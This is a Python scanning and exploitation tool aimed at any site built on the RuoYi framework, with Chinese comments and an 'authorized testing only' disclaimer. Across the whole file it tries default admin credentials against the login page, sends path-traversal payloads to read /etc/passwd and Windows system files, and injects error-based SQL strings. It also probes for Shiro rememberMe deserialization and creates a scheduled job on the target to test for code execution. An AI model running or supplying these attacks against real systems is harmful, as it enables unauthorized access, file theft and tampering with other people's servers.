#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RuoYi 若依框架 - 漏洞综合检测与利用工具
仅用于授权的安全测试与漏洞验证，禁止用于未授权测试。
"""

import argparse
import re
import sys
import urllib.parse
from typing import Optional, Tuple, Callable
from urllib.request import Request, urlopen
import ssl
import json

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

DEFAULT_CREDENTIALS = [
    ("admin", "123456"),
    ("admin", "admin123"),
    ("admin", "admin888"),
    ("ruoyi", "admin"),
    ("druid", "druid"),
]

FILE_DOWNLOAD_PAYLOADS = [
    "/profile/../../../../etc/passwd",
    "/profile/../../../../Windows/win.ini",
    "/profile/../../../../Windows/System32/drivers/etc/hosts",
]


def normalize_url(base: str) -> str:
    base = base.strip().rstrip("/")
    if not base.startswith(("http://", "https://")):
        base = "http://" + base
    return base


def get_session(timeout: int = 15, verify_ssl: bool = False):
    if HAS_REQUESTS:
        s = requests.Session()
        s.verify = verify_ssl
        s.timeout = timeout
        retries = Retry(total=2, backoff_factor=0.5)
        s.mount("http://", HTTPAdapter(max_retries=retries))
        s.mount("https://", HTTPAdapter(max_retries=retries))
        if not verify_ssl:
            requests.packages.urllib3.disable_warnings()
        return s
    return None


def http_get(url: str, timeout: int = 15, headers: Optional[dict] = None, cookies: Optional[dict] = None,
             verify_ssl: bool = False, session=None):
    headers = headers or {}
    if "User-Agent" not in headers:
        headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) RuoYi-Scanner/1.0"
    if HAS_REQUESTS and session:
        r = session.get(url, timeout=timeout, headers=headers, cookies=cookies or {}, verify=verify_ssl)
        return r.status_code, r.headers, r.text, r.cookies.get_dict()
    req = Request(url, headers=headers)
    ctx = ssl.create_default_context()
    if not verify_ssl:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    with urlopen(req, timeout=timeout, context=ctx) as resp:
        return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace"), {}


def http_post(url: str, data: Optional[dict] = None, timeout: int = 15, headers: Optional[dict] = None,
              cookies: Optional[dict] = None, verify_ssl: bool = False, session=None):
    headers = headers or {}
    if "User-Agent" not in headers:
        headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) RuoYi-Scanner/1.0"
    if HAS_REQUESTS and session:
        r = session.post(url, data=data or {}, timeout=timeout, headers=headers, cookies=cookies or {}, verify=verify_ssl)
        return r.status_code, r.headers, r.text, r.cookies.get_dict()
    data_bytes = urllib.parse.urlencode(data or {}).encode() if data else b""
    req = Request(url, data=data_bytes, headers={**headers, "Content-Type": "application/x-www-form-urlencoded"}, method="POST")
    ctx = ssl.create_default_context()
    if not verify_ssl:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    with urlopen(req, timeout=timeout, context=ctx) as resp:
        return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace"), {}


def check_fingerprint(base_url: str, timeout: int, session) -> Tuple[bool, list]:
    found = []
    for path in ["/login", "/captchaImage"]:
        url = base_url.rstrip("/") + path
        try:
            code, _, body, _ = http_get(url, timeout=timeout, session=session)
            if code == 200:
                if "若依" in body or "ruoyi" in body.lower() or "RuoYi" in body:
                    found.append(f"RuoYi 特征: {path}")
                if path == "/captchaImage" and ("uuid" in body or "img" in body.lower() or "data:" in body):
                    found.append("captchaImage 接口存在")
        except Exception:
            pass
    return len(found) > 0, found


def get_captcha_uuid(base_url: str, timeout: int, session) -> Optional[str]:
    url = base_url.rstrip("/") + "/captchaImage"
    try:
        code, _, body, _ = http_get(url, timeout=timeout, session=session)
        if code != 200:
            return None
        m = re.search(r'"uuid"\s*:\s*"([^"]+)"', body)
        if m:
            return m.group(1)
        m = re.search(r'uuid["\']?\s*[:=]\s*["\']([^"\']+)', body, re.I)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def check_weak_password(base_url: str, timeout: int, session, credentials: list) -> Tuple[bool, Optional[str]]:
    login_url = base_url.rstrip("/") + "/login"
    uuid = get_captcha_uuid(base_url, timeout, session) or "scan"
    for username, password in credentials:
        try:
            data = {"username": username, "password": password, "code": "1", "uuid": uuid}
            code, _, body, _ = http_post(login_url, data=data, timeout=timeout, session=session)
            if code == 200 and ("token" in body or "成功" in body or "success" in body.lower()):
                try:
                    j = json.loads(body)
                    if j.get("code") == 200 or j.get("token"):
                        return True, f"{username}:{password}"
                except Exception:
                    if "token" in body:
                        return True, f"{username}:{password}"
        except Exception:
            continue
    return False, None


def check_shiro_rememberme(base_url: str, timeout: int, session) -> Tuple[bool, str]:
    url = base_url.rstrip("/") + "/"
    try:
        headers = {"Cookie": "rememberMe=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="}
        code, resp_headers, _, _ = http_get(url, timeout=timeout, headers=headers, session=session)
        h = resp_headers if isinstance(resp_headers, dict) else dict(resp_headers)
        set_cookie = str(h.get("Set-Cookie", h.get("set-cookie", "")))
        if "rememberMe=deleteMe" in set_cookie or "rememberme=deleteme" in set_cookie.lower():
            return True, "存在 Shiro RememberMe，可能受默认密钥反序列化 RCE 影响"
    except Exception as e:
        return False, str(e)
    return False, "未检测到 Shiro RememberMe 特征"


def check_arbitrary_file_download(base_url: str, timeout: int, session, cookie: Optional[dict] = None) -> Tuple[bool, list]:
    resource_url = base_url.rstrip("/") + "/common/download/resource"
    results = []
    for payload in FILE_DOWNLOAD_PAYLOADS:
        url = resource_url + "?resource=" + urllib.parse.quote(payload, safe="")
        try:
            code, _, body, _ = http_get(url, timeout=timeout, cookies=cookie, session=session)
            if code == 200 and body and ("root:" in body or "[extensions]" in body.lower() or "localhost" in body or "for 16-bit" in body):
                results.append(f"可能读取到系统文件: resource={payload}")
        except Exception:
            pass
    return len(results) > 0, results


def check_sqli_dept(base_url: str, timeout: int, session, cookie: Optional[dict]) -> Tuple[bool, str]:
    url = base_url.rstrip("/") + "/system/dept/edit"
    for data in [{"params[dataScope]": "and extractvalue(1,concat(0x7e,(select user()),0x7e))"}, {"deptName": "test' and 1=1--"}]:
        try:
            code, _, body, _ = http_post(url, data=data, timeout=timeout, cookies=cookie, session=session)
            if code == 200 and ("XPATH" in body or "syntax" in body or "~root" in body):
                return True, f"SQL 注入特征: {list(data.keys())}"
        except Exception:
            pass
    return False, "未发现明显 SQL 注入"


def check_job_rce(base_url: str, timeout: int, session, cookie: Optional[dict]) -> Tuple[bool, list]:
    results = []
    try:
        code, _, _ = http_get(base_url.rstrip("/") + "/monitor/job/list", timeout=timeout, cookies=cookie, session=session)[:3]
        if code == 200:
            results.append("定时任务列表可访问: /monitor/job/list")
        code2, _, body2 = http_post(base_url.rstrip("/") + "/monitor/job/add", data={
            "jobName": "scanner_test", "jobGroup": "DEFAULT", "invokeTarget": "ruoYiConfig.getProfile()",
            "cronExpression": "0 0 0 1 1 ? 2099", "status": "1",
        }, timeout=timeout, cookies=cookie, session=session)[:3]
        if code2 == 200 and ("成功" in body2 or "success" in body2 or 'code":200' in body2):
            results.append("可添加定时任务 /monitor/job/add，存在 RCE 风险")
    except Exception as e:
        results.append(str(e))
    return len(results) > 0, results


def check_sensitive_leak(base_url: str, timeout: int, session) -> Tuple[bool, list]:
    results = []
    try:
        code, _, body = http_get(base_url.rstrip("/") + "/login", timeout=timeout, session=session)[:3]
        if code == 200:
            if "password" in body and ("明文" in body or "plaintext" in body.lower()):
                results.append("可能存在敏感信息明文 (CVE-2025-4537)")
            if "druid" in body.lower():
                results.append("页面提及 druid，可检查 /druid 控制台")
    except Exception:
        pass
    return len(results) > 0, results


def _log(msg: str, log_callback: Optional[Callable[[str], None]] = None) -> None:
    if log_callback:
        log_callback(msg)
    else:
        print(msg)


def run_scan(base_url: str, timeout: int = 15, skip_auth_checks: bool = False,
             custom_creds: Optional[list] = None, verify_ssl: bool = False,
             log_callback: Optional[Callable[[str], None]] = None, version: Optional[str] = None):
    base_url = normalize_url(base_url)
    session = get_session(timeout=timeout, verify_ssl=verify_ssl) if HAS_REQUESTS else None
    credentials = custom_creds or DEFAULT_CREDENTIALS
    cookie = None
    report = []

    _log(f"[*] 目标: {base_url}", log_callback)
    if version:
        _log(f"[*] 指定版本: {version}", log_callback)
    _log("[*] 开始 RuoYi 漏洞综合检测 ...", log_callback)

    is_ruoyi, fp_info = check_fingerprint(base_url, timeout, session)
    if is_ruoyi:
        _log("[+] 指纹: 疑似 RuoYi 框架", log_callback)
        for s in fp_info:
            _log(f"    - {s}", log_callback)
        report.append(("指纹", True, fp_info))
    else:
        _log("[-] 指纹: 未明显识别为 RuoYi", log_callback)
        report.append(("指纹", False, []))

    weak_ok, cred = check_weak_password(base_url, timeout, session, credentials)
    if weak_ok:
        _log(f"[+] 弱口令: {cred}", log_callback)
        report.append(("弱口令", True, [cred]))
    else:
        _log("[-] 弱口令: 未命中", log_callback)
        report.append(("弱口令", False, []))

    shiro_ok, shiro_msg = check_shiro_rememberme(base_url, timeout, session)
    _log(f"[{'+' if shiro_ok else '-'}] Shiro: {shiro_msg}", log_callback)
    report.append(("Shiro RememberMe", shiro_ok, [shiro_msg]))

    file_ok, file_res = check_arbitrary_file_download(base_url, timeout, session, cookie)
    if file_ok:
        _log("[+] 任意文件下载: 可能存在", log_callback)
        for r in file_res:
            _log(f"    - {r}", log_callback)
        report.append(("任意文件下载", True, file_res))
    else:
        _log("[-] 任意文件下载: 未验证成功", log_callback)
        report.append(("任意文件下载", False, []))

    if not skip_auth_checks:
        sqli_ok, sqli_msg = check_sqli_dept(base_url, timeout, session, cookie)
        _log(f"[{'+' if sqli_ok else '-'}] SQL 注入: {sqli_msg}", log_callback)
        report.append(("SQL 注入(dept)", sqli_ok, [sqli_msg]))
        job_ok, job_res = check_job_rce(base_url, timeout, session, cookie)
        if job_ok:
            _log("[+] 定时任务 RCE 风险:", log_callback)
            for r in job_res:
                _log(f"    - {r}", log_callback)
            report.append(("定时任务RCE", True, job_res))
        else:
            _log("[-] 定时任务: 未验证", log_callback)
            report.append(("定时任务RCE", False, []))

    leak_ok, leak_res = check_sensitive_leak(base_url, timeout, session)
    if leak_ok:
        _log("[+] 敏感信息泄露:", log_callback)
        for r in leak_res:
            _log(f"    - {r}", log_callback)
        report.append(("敏感信息泄露", True, leak_res))
    else:
        report.append(("敏感信息泄露", False, []))

    _log("[*] 检测完成。", log_callback)
    return report


def main():
    parser = argparse.ArgumentParser(description="RuoYi 漏洞综合检测 (仅授权测试)")
    parser.add_argument("-u", "--url", required=True, help="目标 URL")
    parser.add_argument("-t", "--timeout", type=int, default=15, help="超时(秒)")
    parser.add_argument("--skip-auth", action="store_true", help="跳过需登录的检测")
    parser.add_argument("-o", "--output", help="报告 JSON 文件")
    args = parser.parse_args()

    report = run_scan(args.url, timeout=args.timeout, skip_auth_checks=args.skip_auth, verify_ssl=False)
    out = [{"name": n, "vulnerable": v, "detail": d} for n, v, d in report]
    if args.output:
        with open(args.output, "w", encoding="utf-8") as f:
            json.dump(out, f, ensure_ascii=False, indent=2)
        print(f"\n[*] 报告: {args.output}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
